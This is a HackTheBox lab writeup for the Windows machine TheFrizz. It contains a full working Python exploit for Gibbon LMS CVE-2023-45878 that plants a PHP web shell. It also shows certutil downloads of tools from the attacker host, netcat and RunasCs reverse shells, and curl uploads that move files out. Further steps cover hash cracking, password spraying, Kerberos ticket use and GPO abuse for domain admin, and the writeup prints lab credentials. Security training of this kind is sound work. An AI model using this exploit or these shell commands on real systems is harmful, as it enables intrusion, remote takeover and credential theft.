---
description: >-
  HackTheBox Medium Windows writeup covering Gibbon LMS CVE-2023-45878, MySQL
  tunnelling, Kerberos access, credential recovery, and Active Directory GPO
  abuse.
icon: microsoft
---

# TheFrizz HackTheBox Writeup: Gibbon LMS RCE and GPO Abuse

{% embed url="https://app.hackthebox.com/machines/thefrizz" %}

{% hint style="warning" %}
**Skills covered**

* Gibbon LMS arbitrary file write and remote code execution
* MySQL tunnelling, password cracking, and Kerberos authentication
* Active Directory enumeration and Group Policy abuse
{% endhint %}

## TheFrizz — HackTheBox Windows Medium

This writeup documents the complete attack path for the HackTheBox lab.

### Reconnaissance

#### Prepare the workspace

```bash
mkdir {nmap, content,script,exploit}

ping -c 1 10.129.232.168
```

<figure><img src="../../.gitbook/assets/image (4) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

#### Scan all TCP ports

```bash
nmap -p- --open -sS --min-rate 5000 -Pn -vvv 10.129.232.168 -oG allPorts
```

The scan exposes the following ports:

> 22,53,80,88,135,139,389,445,464,593,636,3268,3269,9389,49664,49667,49670,50384,50388,50398

<figure><img src="../../.gitbook/assets/image (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

#### Identify the exposed services

{% code overflow="wrap" %}
```bash
nmap -sCV -p22,53,80,88,135,139,389,445,464,593,636,3268,3269,9389,49664,49667,49670,50384,50388,50398 10.129.232.168 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The exposed services identify an Active Directory domain. Add its hostnames locally.

{% code overflow="wrap" %}
```bash
echo '10.129.232.168 frizz.htb frizzdc.frizz.htb' >> /etc/hosts
```
{% endcode %}

Port `80` serves the `frizzdc.frizz.htb` virtual host.

<figure><img src="../../.gitbook/assets/image (3) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The login page identifies [Gibbon](https://gibbonedu.org) version `25.0.00`.

<figure><img src="../../.gitbook/assets/image (5) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

### Initial access — Gibbon LMS arbitrary file write

Gibbon LMS `<= 25.0.1` is vulnerable to [CVE-2023-45878](https://nvd.nist.gov/vuln/detail/CVE-2023-45878). The affected endpoint permits an unauthenticated arbitrary file write. Use the following proof of concept to upload a PHP web shell.

{% code overflow="wrap" %}
```python
#!/usr/bin/python3
# CVE-2023-45878
# Gibbon LMS <= 25.0.1 allows arbitrary file write because the
# rubrics_visualise_saveAjax.php does not require authentication. The endpoint
# accepts the img, path, and gibbonPersonID parameters. The img parameter is
# expected to be a bas64 encoded image. If the path parameter is set, the
# defined path is used as the destination folder, concatenated with the
# absolute path of the installation directory. The content of the img parameter
# is base64 decoded and written to the defined file path. This allows creation
# of PHP files that permit unauthenticated Remove Code Execution (RCE).
#
# References: 
# https://herolab.usd.de/security-advisories/usd-2023-0025/
# https://nvd.nist.gov/vuln/detail/CVE-2023-45878
#
# This script will attempt to perform an arbitrary write to upload 
# a PHP webshell and then present user with an `interactive`` command prompt.

import requests, sys, base64, random, string

if len(sys.argv) != 2:
    print(f'Usage: python3 {sys.argv[0]} url')
    print(f'Example: python3 {sys.argv[0]} http://example.com')
    sys.exit(1)

# Upload the php webshell and return the filename
def upload_payload(url: str) -> str:
    payload = f'''<?php echo system($_GET['cmd'] . ' 2>&1');?>'''
    encoded_payload = base64.b64encode(payload.encode('utf-8')).decode('utf-8')
    file_name = ''.join(random.choices(string.ascii_letters, k=4))
    route = '/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php'
    data = {'img': f'image/png;{file_name},{encoded_payload}', 
        'path':f'{file_name}.php', 
        'gibbonPersonID':'0000000001'}
    req = requests.post(url+route,data=data)
    if req.status_code != 200:
        print(f'[-] Failed to upload web shell to {url+route}')
        sys.exit()
    
    print(f'[+] Successfully uploaded web shell to {url}/Gibbons-LMS/{file_name}.php')
    return file_name

url = sys.argv[1]
file_name = upload_payload(url)

print(f"[*] Here's your shell:")

while (True):
    cmd = input(f'{file_name}.php?cmd=> ')
    if cmd.rstrip('\n') == 'exit':
        print('Exiting...')
        sys.exit()
    response = requests.get(url+f'/Gibbon-LMS/{file_name}.php?cmd={cmd}')
    if len(response.text) != 0:
        if '404 Not Found' in response.text:
            print('[-] Server appears to have performed cleanup and payload is gone, re-establishing web shell.')
            file_name = upload_payload(url)
            print('[*] Resubmitting your command.')
            response = requests.get(url+f'/Gibbon-LMS/{file_name}.php?cmd={cmd}')
        
        print(response.text)
    else: print('[-] Something went wrong! :(')
```
{% endcode %}

Save the script as `exploit.py` and run it against the target.

{% code overflow="wrap" %}
```bash
python3 exploit.py http://frizzdc.frizz.htb    
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (6) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The exploit creates a web shell at the returned location.

{% code overflow="wrap" %}
```bash
http://frizzdc.frizz.htb/Gibbons-LMS/FUOV.php
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (7) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

### Obtain a reverse shell

Use Netcat to obtain an interactive Windows command shell.

#### Create a temporary directory

{% code overflow="wrap" %}
```bash
dir c:\

mkdir c:\temp
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (8) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

#### Prepare and transfer Netcat

{% code overflow="wrap" %}
```bash
locate nc.exe
cp /opt/lists/seclists/Web-Shells/FuzzDB/nc.exe .
```
{% endcode %}

Download the binary to the target.

{% code overflow="wrap" %}
```bash
certutil -urlcache -split -f "http://10.10.15.2:8081/nc.exe" "C:\Temp\nc.exe"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (9) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Start a listener on port `4444`.

{% code overflow="wrap" %}
```bash
rlwrap nc -lvnp 4444
```
{% endcode %}

Execute the reverse shell on the target.

{% code overflow="wrap" %}
```bash
C:\temp\nc.exe -e cmd 10.10.15.2 4444
```
{% endcode %}

This returns a command shell.

<figure><img src="../../.gitbook/assets/image (10) (1) (1).png" alt=""><figcaption></figcaption></figure>

### Recover application credentials

The application's `config.php` contains database credentials.

{% code overflow="wrap" %}
```bash
$databaseServer = 'localhost';
$databaseUsername = 'MrGibbonsDB';
$databasePassword = 'MisterGibbs!Parrot!?1';
$databaseName = 'gibbon';
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (11) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

List listening ports and confirm that MySQL is only locally accessible.

{% code overflow="wrap" %}
```powershell
Get-NetTCPConnection | Where-Object State -Eq 'Listen'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (12) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

### Tunnel the MySQL service

Transfer Chisel to the target.

{% code overflow="wrap" %}
```bash
certutil -urlcache -split -f "http://10.10.15.2:8081/chisel.exe" "C:\Temp\chisel.exe"
```
{% endcode %}

Start a Chisel server on the attacking host.

{% code overflow="wrap" %}
```bash
chisel server -p 9999 --socks5 --reverse
```
{% endcode %}

Create a reverse port forward from Windows.

{% code overflow="wrap" %}
```bash
chisel.exe client 10.10.15.2:9999 R:1234:127.0.0.1:3306
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (13) (1) (1).png" alt=""><figcaption></figcaption></figure>

Connect to the forwarded MySQL service.

{% code overflow="wrap" %}
```bash
mysql -h "127.0.0.1" -P "1234" -u "MrGibbonsDB" -p
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (14) (1) (1).png" alt=""><figcaption></figcaption></figure>

Select the `gibbon` database and enumerate its tables.

{% code overflow="wrap" %}
```bash
use gibbon;
show tables;
```
{% endcode %}

The database contains 191 tables.

<figure><img src="../../.gitbook/assets/image (15) (1).png" alt=""><figcaption></figcaption></figure>

Query the user table for usernames, hashes, and salts.

{% code overflow="wrap" %}
```bash
select username,passwordStrong,passwordStrongSalt from gibbonPerson;
```
{% endcode %}

The query returns the following hash material:

| username  | passwordStrong                                                   | passwordStrongSalt     |
| --------- | ---------------------------------------------------------------- | ---------------------- |
| f.frizzle | 067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff784242b0b0c03 | /aACFhikmNopqrRTVz2489 |

Format the result for John the Ripper's `dynamic_61` mode.

{% code overflow="wrap" %}
```bash
$dynamic_61$067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff784242b0b0c03$/aACFhikmNopqrRTVz2489
```
{% endcode %}

Crack the password hash with `rockyou.txt`.

{% code overflow="wrap" %}
```bash
john --format=dynamic_61 --wordlist=/usr/share/wordlists/rockyou.txt hash
```
{% endcode %}

The recovered password is:

`Jenni_Luvs_Magic23`

<figure><img src="../../.gitbook/assets/image (16) (1).png" alt=""><figcaption></figcaption></figure>

### Authenticate over SMB with Kerberos

Direct SMB authentication fails.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.168 -u 'f.frizzle' -p 'Jenni_Luvs_Magic23'
```
{% endcode %}

Synchronize time with the domain controller, then authenticate using Kerberos.

{% code overflow="wrap" %}
```bash
faketime "$(rdate -n 10.129.232.168 -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh
nxc smb 10.129.232.168 -u 'f.frizzle' -p 'Jenni_Luvs_Magic23' -k
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2786).png" alt=""><figcaption></figcaption></figure>

#### Enumerate domain users

```bash
nxc smb 10.129.232.168 -u 'f.frizzle' -p 'Jenni_Luvs_Magic23' -k --users

nxc smb 10.129.232.168 -u 'f.frizzle' -p 'Jenni_Luvs_Magic23' -k --users | awk '{print $5}' > users.txt
```

> Administrator\
> Guest\
> krbtgt\
> f.frizzle\
> w.li\
> h.arm\
> M.SchoolBus\
> d.hudson\
> k.franklin\
> l.awesome\
> t.wright\
> r.tennelli\
> J.perlstein\
> a.perlstein\
> p.terese\
> v.frizzle\
> g.frizzle\
> c.sandiego\
> c.ramon\
> m.ramon\
> w.Webservice

<figure><img src="../../.gitbook/assets/image (2789).png" alt=""><figcaption></figcaption></figure>

Request a Ticket Granting Ticket (TGT) for `f.frizzle`.

```bash
getTGT.py 'frizz.htb/f.frizzle:Jenni_Luvs_Magic23' -dc-ip 10.129.232.168
```

Export the Kerberos credential cache.

```bash
export KRB5CCNAME=f.frizzle.ccache
```

<figure><img src="../../.gitbook/assets/image (2790).png" alt=""><figcaption></figcaption></figure>

Attempt SSH authentication with the Kerberos ticket.

```bash
ssh f.frizzle@10.129.13.189 -K
```

The first attempt fails:

{% hint style="danger" %}
f.frizzle@frizz.htb: Permission denied (gssapi-with-mic,keyboard-interactive).
{% endhint %}

Verbose output confirms that SSH accepts GSSAPI or keyboard-interactive authentication:

{% hint style="warning" %}
debug1: Authentications that can continue: gssapi-with-mic,keyboard-interactive\
debug1: Next authentication method: keyboard-interactive\
debug1: Authentications that can continue: gssapi-with-mic,keyboard-interactive\
debug1: No more authentication methods to try.
{% endhint %}

<figure><img src="../../.gitbook/assets/image (2792).png" alt=""><figcaption></figcaption></figure>

Correct the `/etc/hosts` entry by placing the domain controller hostname first:

> 10.129.13.189 frizzdc.frizz.htb frizz.htb

Configure `/etc/krb5.conf` for the `FRIZZ.HTB` realm:

{% code overflow="wrap" expandable="true" %}
```bash
[libdefaults]
    default_realm = FRIZZ.HTB
    dns_lookup_realm = false
    dns_lookup_kdc = false
    ticket_lifetime = 24h
    forwardable = true

[realms]
    FRIZZ.HTB = {
        kdc = frizzdc.frizz.htb
        admin_server = frizzdc.frizz.htb
    }

[domain_realm]
    .frizz.htb = FRIZZ.HTB
    frizz.htb = FRIZZ.HTB

```
{% endcode %}

Retry the SSH connection:

```bash
ssh f.frizzle@10.129.13.189 -K
```

This grants access and retrieves the user flag.

<figure><img src="../../.gitbook/assets/image (2874).png" alt=""><figcaption></figcaption></figure>

### Recover WAPT credentials from the Recycle Bin

An Administrator-controlled task runs the following script every five minutes:

```powershell
set-content -value "9a42de6c34b54adcb741abbb2700dd82" -path "c:\users\f.frizzle\desktop\user.txt"
$shell=new-object -com shell.application
$bin = $shell.namespace(0xa)
if((`$bin.items()|measure).count -lt 1){
$item = $shell.namespace(0).parsename("C:\users\f.frizzle\AppData\Local\Temp\MyMiles_Beta.zip")
$item.invokeverb("delete")
```

<figure><img src="../../.gitbook/assets/image (2891).png" alt=""><figcaption></figcaption></figure>

The task references `MyMiles_Beta.zip`. Inspect the Recycle Bin:

```bash
cd '$RECYCLE.BIN'

dir -force 
```

The Recycle Bin contains the following SID directory:

```bash
S-1-5-21-2386970044-1145388522-2932701813-1103
```

This directory contains two archives:

* $IE2XMEG.7z
* $RE2XMEG.7z

<figure><img src="../../.gitbook/assets/image (2898).png" alt=""><figcaption></figcaption></figure>

Transfer both archives to the attacking host.

```bash
python3 -m uploadserver 8000
```

Run the uploads from the Windows target:

```bash
curl.exe -F 'files=@./$RE2XMEG.7z' http://10.10.15.2:8000/upload

curl.exe -F 'files=@./$IE2XMEG.7z' http://10.10.15.2:8000/upload
```

<figure><img src="../../.gitbook/assets/image (2903).png" alt=""><figcaption></figcaption></figure>

The extracted content includes a WAPT installation.

<figure><img src="../../.gitbook/assets/image (2904).png" alt=""><figcaption></figcaption></figure>

The `config` directory contains these files:

> ca-192.168.120.158.crt
>
> ca-192.168.120.158.pem
>
> forward\_ssl\_auth.conf
>
> require\_ssl\_auth.conf
>
> uwsgi\_params
>
> waptserver.ini\
> waptserver.ini.template

The `waptserver.ini` file contains several secrets:

{% code overflow="wrap" expandable="true" %}
```bash
secret_key = ylPYfn9tTU9IDu9yssP2luKhjQijHKvtuxIzX9aWhPyYKtRO7tMSq5sEurdTwADJ
server_uuid = 646d0847-f8b8-41c3-95bc-51873ec9ae38
token_secret_key = 5jEKVoXmYLSpi5F7plGPB4zII5fpx0cYhGKX5QC0f7dkYpYmkeTXiFlhEJtZwuwD
wapt_password = IXN1QmNpZ0BNZWhUZWQhUgo=
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2912).png" alt=""><figcaption></figcaption></figure>

The `wapt_password` value is Base64-encoded. Decoding it returns `!suBcig@MehTed!R`.

{% code overflow="wrap" expandable="true" %}
```bash
echo 'IXN1QmNpZ0BNZWhUZWQhUgo=' | base64 -d
```
{% endcode %}

Spray the recovered password against the discovered users. It belongs to `M.SchoolBus`.

{% code overflow="wrap" expandable="true" %}
```bash
nxc smb 10.129.13.189 -u users.txt -p '!suBcig@MehTed!R' -k --continue-on-success
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2916).png" alt=""><figcaption></figcaption></figure>

Request a TGT for `M.SchoolBus`.

{% code overflow="wrap" expandable="true" %}
```bash
getTGT.py 'frizz.htb/M.SchoolBus:!suBcig@MehTed!R' -dc-ip 10.129.13.189
```
{% endcode %}

Export the new credential cache.

{% code overflow="wrap" expandable="true" %}
```bash
export KRB5CCNAME=M.SchoolBus.ccache
```
{% endcode %}

Connect over SSH with Kerberos.

{% code overflow="wrap" expandable="true" %}
```bash
ssh m.schoolbus@10.129.13.189 -K
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2929).png" alt=""><figcaption></figcaption></figure>

Inspect the user's security context and group memberships.

{% code overflow="wrap" expandable="true" %}
```bash
whoami /all
```
{% endcode %}

The account belongs to **Group Policy Creator Owners**.

<figure><img src="../../.gitbook/assets/image (2941).png" alt=""><figcaption></figcaption></figure>

### Escalate through Group Policy

Membership in **Group Policy Creator Owners** permits GPO creation. Use GPOMap to identify GPOs that this account can modify.

GPOMap - Active Directory GPO Enumeration & Abuse Detection Tool

{% embed url="https://github.com/q3alique/GPOMap" %}

Run the tool:

{% code overflow="wrap" expandable="true" %}
```bash
.\GPOMap.ps1
```
{% endcode %}

The results identify two abuse opportunities:

{% hint style="danger" %}
\[!] Abuse Opportunities:

\[!] can modify Default Domain Policy\
\[!] can modify Default Domain Controllers Policy
{% endhint %}

<figure><img src="../../.gitbook/assets/image (6) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Create a new GPO named `localadmin`.

{% code overflow="wrap" expandable="true" %}
```powershell
New-GPO -Name "localadmin"
```
{% endcode %}

Link the GPO to the Domain Controllers organizational unit.

{% code overflow="wrap" expandable="true" %}
```powershell
New-GPLink -Name "localadmin" -Target "OU=Domain Controllers,DC=frizz,DC=htb"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Download SharpGPOAbuse:

{% embed url="https://github.com/byronkg/SharpGPOAbuse/releases/download/1.0/SharpGPOAbuse.exe" %}

Add `M.SchoolBus` to the local Administrators group through the new GPO.

{% code overflow="wrap" expandable="true" %}
```bash
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount M.SchoolBus --GPOName localadmin --Force
```
{% endcode %}

Force Group Policy to refresh.

{% code overflow="wrap" expandable="true" %}
```bash
gpupdate /force
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Confirm local Administrators group membership.

{% code overflow="wrap" expandable="true" %}
```bash
net localgroup Administrators
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

### Obtain an Administrator shell

With local administrator privileges, use RunasCs to start a reverse shell.

{% embed url="https://github.com/antonioCoco/RunasCs/releases/tag/v1.5" %}

Transfer the binary to the target.

{% code overflow="wrap" expandable="true" %}
```bash
certutil -urlcache -split -f "http://10.10.15.2:8000/RunasCs.exe" "C:\Temp\RunasCs.exe"
```
{% endcode %}

Start a listener, then execute RunasCs.

{% code overflow="wrap" expandable="true" %}
```bash
rlwrap nc -nlvp 4444
```
{% endcode %}

{% code overflow="wrap" expandable="true" %}
```bash
.\RunasCs.exe "m.schoolbus" '!suBcig@MehTed!R' powershell.exe -r 10.10.15.2:4444
```
{% endcode %}

The listener receives the privileged connection.

<figure><img src="../../.gitbook/assets/image (2943).png" alt=""><figcaption></figcaption></figure>

The elevated shell can access the Administrator directory and retrieve the root flag.

<figure><img src="../../.gitbook/assets/image (2950).png" alt=""><figcaption></figcaption></figure>
